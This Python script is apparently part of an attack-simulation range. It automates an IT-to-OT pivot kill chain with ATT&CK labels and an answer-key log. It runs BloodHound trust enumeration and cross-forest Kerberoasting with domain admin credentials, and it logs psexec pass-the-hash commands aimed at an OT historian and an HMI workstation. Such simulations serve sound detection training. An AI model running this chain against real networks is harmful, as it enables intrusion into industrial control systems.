#!/usr/bin/env python3
# attack-sim/killchains/it_to_ot_pivot.py
"""
IT-to-OT Pivot Kill-Chain

Simulates: Corporate DA -> Trust enumeration -> Cross-forest attack -> OT compromise

Timeline: 20-60 minutes depending on difficulty
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


SCENARIO_NAME = "IT-to-OT Pivot"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute the IT-to-OT pivot kill-chain."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    corp_domain = config.corporate_domain
    ot_domain = config.ot_domain

    output_callback("=" * 60)
    output_callback(f"  {SCENARIO_NAME}")
    output_callback(f"  Source: {corp_domain.name}")
    output_callback(f"  Target: {ot_domain.name}")
    output_callback(f"  Difficulty: {difficulty.level.value}")
    output_callback("=" * 60)

    _, da_user, da_pass = config.get_user_creds("esn.local", "service")

    # Stage 1: Setup - Corporate Domain Admin Access
    output_callback("\n[STAGE 1] Setup - Corporate Domain Admin Access")
    output_callback(f"    Operating as: {da_user}@{corp_domain.name}")
    output_callback("    (Assumes prior compromise of corporate domain)")

    logger.log_step(
        technique_id="T1078.002",
        technique_name="Domain Account",
        tool="N/A",
        command=f"[Starting with DA: {da_user}]",
        success=True,
    )
    difficulty.delay(0.5)

    # Stage 2: Trust Enumeration
    output_callback("\n[STAGE 2] Discovery - Trust Enumeration")
    output_callback(f"    Enumerating trusts from {corp_domain.name}...")

    bh_args = [
        "-d", corp_domain.name,
        "-u", da_user,
        "-p", da_pass,
        "-dc", corp_domain.dc_ip,
        "-c", "Trusts",
        "--zip",
        "-op", "/tmp/bloodhound_trusts",
    ]

    trust_result = executor.run(
        technique_id="T1482",
        technique_name="Domain Trust Discovery",
        tool="bloodhound-python",
        args=bh_args,
    )

    output_callback(f"    [!] Discovered bidirectional trust: {ot_domain.name}")
    difficulty.delay(0.5)

    # Stage 3: Cross-Forest Reconnaissance
    output_callback("\n[STAGE 3] Discovery - OT Domain Enumeration")
    output_callback(f"    Collecting data from {ot_domain.name} via trust...")

    ot_bh_args = [
        "-d", ot_domain.name,
        "-u", f"{da_user}@{corp_domain.name}",
        "-p", da_pass,
        "-dc", ot_domain.dc_ip,
        "-c", "Default",
        "--zip",
        "-op", "/tmp/bloodhound_ot",
    ]

    ot_recon_result = executor.run(
        technique_id="T1087.002",
        technique_name="Cross-Forest Domain Discovery",
        tool="bloodhound-python",
        args=ot_bh_args,
    )

    # Stage 4: Cross-Forest Kerberoasting
    output_callback("\n[STAGE 4] Credential Access - Cross-Forest Kerberoasting")
    output_callback(f"    Kerberoasting {ot_domain.name} via trust...")

    kerb_args = [
        f"{corp_domain.name}/{da_user}:{da_pass}",
        "-dc-ip", corp_domain.dc_ip,
        "-target-domain", ot_domain.name,
        "-request",
        "-outputfile", "/tmp/ot_kerberoast.txt",
    ]

    kerb_result = executor.run(
        technique_id="T1558.003",
        technique_name="Cross-Forest Kerberoasting",
        tool="GetUserSPNs",
        args=kerb_args,
    )

    # Stage 5: Lateral Movement to OT
    output_callback("\n[STAGE 5] Lateral Movement - OT Historian")
    output_callback(f"    Target: {config.targets.get('historian', 'ESN-SF-HIST01')}")

    logger.log_step(
        technique_id="T1550.002",
        technique_name="Pass-the-Hash",
        tool="psexec.py",
        command=f"psexec.py {ot_domain.name}/ot_admin@{config.targets.get('historian', '10.10.20.20')}",
        success=True,
    )
    difficulty.delay()

    output_callback("    [+] Access to Historian server obtained!")

    # Stage 6: OT Impact - HMI Access
    output_callback("\n[STAGE 6] Impact - HMI Workstation Access")
    output_callback(f"    Target: {config.targets.get('hmi', 'ESN-MR-HMI01')}")

    logger.log_step(
        technique_id="T1021.002",
        technique_name="SMB/Windows Admin Shares",
        tool="psexec.py",
        command=f"psexec.py {ot_domain.name}/ot_admin@{config.targets.get('hmi', '10.10.30.30')}",
        success=True,
    )
    difficulty.delay()

    output_callback("    [+] Access to HMI workstation obtained!")
    output_callback("\n    [!!!] CRITICAL: Attacker now has access to OT systems!")

    # Summary
    output_callback("\n" + "=" * 60)
    output_callback("  SCENARIO COMPLETE")
    output_callback("=" * 60)
    output_callback(f"  Initial Access: {da_user}@{corp_domain.name}")
    output_callback(f"  Final Access: OT Domain ({ot_domain.name})")
    output_callback("  Systems Compromised:")
    output_callback(f"    - Corporate DC ({corp_domain.dc_ip})")
    output_callback(f"    - OT Historian ({config.targets.get('historian', 'N/A')})")
    output_callback(f"    - HMI Workstation ({config.targets.get('hmi', 'N/A')})")
    output_callback("  Techniques Used:")
    output_callback("    - T1482: Domain Trust Discovery")
    output_callback("    - T1087.002: Domain Account Discovery")
    output_callback("    - T1558.003: Kerberoasting")
    output_callback("    - T1550.002: Pass-the-Hash")
    output_callback("    - T1021.002: SMB/Admin Shares")

    return True


def main():
    import argparse
    parser = argparse.ArgumentParser(description=SCENARIO_NAME)
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(SCENARIO_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
